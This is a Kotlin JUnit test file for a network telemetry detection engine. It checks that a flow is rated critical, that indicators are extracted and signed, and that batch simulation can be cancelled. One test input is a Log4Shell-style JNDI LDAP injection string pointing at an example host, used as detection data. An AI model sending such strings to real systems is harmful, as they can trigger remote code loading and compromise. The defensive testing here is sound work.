package com.saki.telemetry.engine

import com.saki.telemetry.core.EvidenceBoundsPolicy
import com.saki.telemetry.core.InMemoryHmacSigner
import com.saki.telemetry.core.IocExtractorEngine
import com.saki.telemetry.core.SakCryptoVault
import com.saki.telemetry.core.SessionAuthState
import com.saki.telemetry.model.GovernanceControl
import com.saki.telemetry.model.SimulationRunRecord
import com.saki.telemetry.model.TelemetryStore
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.cancel
import kotlinx.coroutines.flow.Flow
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.launch
import kotlinx.coroutines.runBlocking
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Pure-JVM verification of [CoreKernelOrchestrator] and [BatchSimulationRunner] via
 * [TelemetryStore] dependency inversion — runs without Room, WorkManager, or Robolectric.
 */
class CoreKernelOrchestratorTest {

    private class InMemoryTelemetryStore : TelemetryStore {
        val verdicts = MutableStateFlow<List<FlowAnomalyVerdict>>(emptyList())
        val runs = MutableStateFlow<List<SimulationRunRecord>>(emptyList())
        val controls = MutableStateFlow<List<GovernanceControl>>(emptyList())

        override val persistedVerdicts: Flow<List<FlowAnomalyVerdict>> = verdicts
        override val simulationRuns: Flow<List<SimulationRunRecord>> = runs
        override val governanceControls: Flow<List<GovernanceControl>> = controls

        override suspend fun persistVerdict(
            verdict: FlowAnomalyVerdict,
            nowEpochMs: Long,
            enforceRetentionNow: Boolean
        ) {
            verdicts.value = listOf(verdict) + verdicts.value
        }

        override suspend fun persistSimulationRun(run: SimulationRunRecord) {
            runs.value = listOf(run) + runs.value
        }

        override suspend fun enforceRetention(nowEpochMs: Long): Int = 0

        override suspend fun clearPersistedVerdicts() {
            verdicts.value = emptyList()
        }

        override suspend fun toggleGovernanceControl(controlId: String, verified: Boolean) {
            controls.value = controls.value.map {
                if (it.controlId == controlId) it.copy(isVerified = verified) else it
            }
        }

        override suspend fun ensureDefaultGovernanceControls() = Unit
    }

    @Test
    fun evaluateAndOrchestrate_enrichesIocsEscalatesVaultAndPersistsViaTelemetryStore() = runBlocking {
        val store = InMemoryTelemetryStore()
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector(vault)
        val orchestrator = CoreKernelOrchestrator(
            detector = detector,
            cryptoVault = vault,
            iocExtractor = IocExtractorEngine(),
            boundsPolicy = EvidenceBoundsPolicy(),
            repository = store
        )

        val verdict = orchestrator.evaluateAndOrchestrate(
            FlowTelemetryPayload(
                flowId = "PURE-JVM-CRIT-1",
                sourceIp = "172.16.99.104",
                destinationIp = "10.0.1.25",
                destinationPort = 8443,
                payloadBytes = "POST /rpc \${jndi:ldap://198.51.100.42:1389/Exploit}".toByteArray(),
                timestampEpochMs = 1_760_000_000_000L
            )
        )

        assertEquals(ThreatTier.CRITICAL, verdict.threatTier)
        assertTrue(verdict.iocArtifacts.any { it.type == "DESER_GADGET" })
        assertTrue(orchestrator.verifyVerdictSignature(verdict))
        assertEquals(1, store.verdicts.value.size)
        assertEquals(1, orchestrator.liveAnomalyFeed.value.size)
        assertTrue(vault.state.value.authState != SessionAuthState.NOMINAL)
    }

    @Test
    fun batchSimulationRunner_runs1KBatchAndCancelsCooperativelyOnPureJvm() = runBlocking {
        val store = InMemoryTelemetryStore()
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector(vault)
        val orchestrator = CoreKernelOrchestrator(
            detector = detector,
            cryptoVault = vault,
            iocExtractor = IocExtractorEngine(),
            boundsPolicy = EvidenceBoundsPolicy(),
            repository = store
        )
        val runner = BatchSimulationRunner(detector, orchestrator, vault, store)

        val result = runner.runBatch(AuditWorkloadSize.ONE_K)
        assertTrue(result.allAssertionsPassed)
        assertEquals(1_000, result.processedCount)
        assertEquals(1, store.runs.value.size)
        assertEquals(4, store.verdicts.value.size)

        var cancelled = false
        val job = launch {
            try {
                runner.runBatch(AuditWorkloadSize.HUNDRED_K) { snapshot ->
                    if (snapshot.processedCount > 0) {
                        this@launch.cancel("Pure-JVM cancellation test")
                    }
                }
            } catch (_: CancellationException) {
                cancelled = true
            }
        }
        job.join()
        assertTrue("Expected cooperative CancellationException", cancelled)
        assertEquals(1, store.runs.value.size)
    }
}
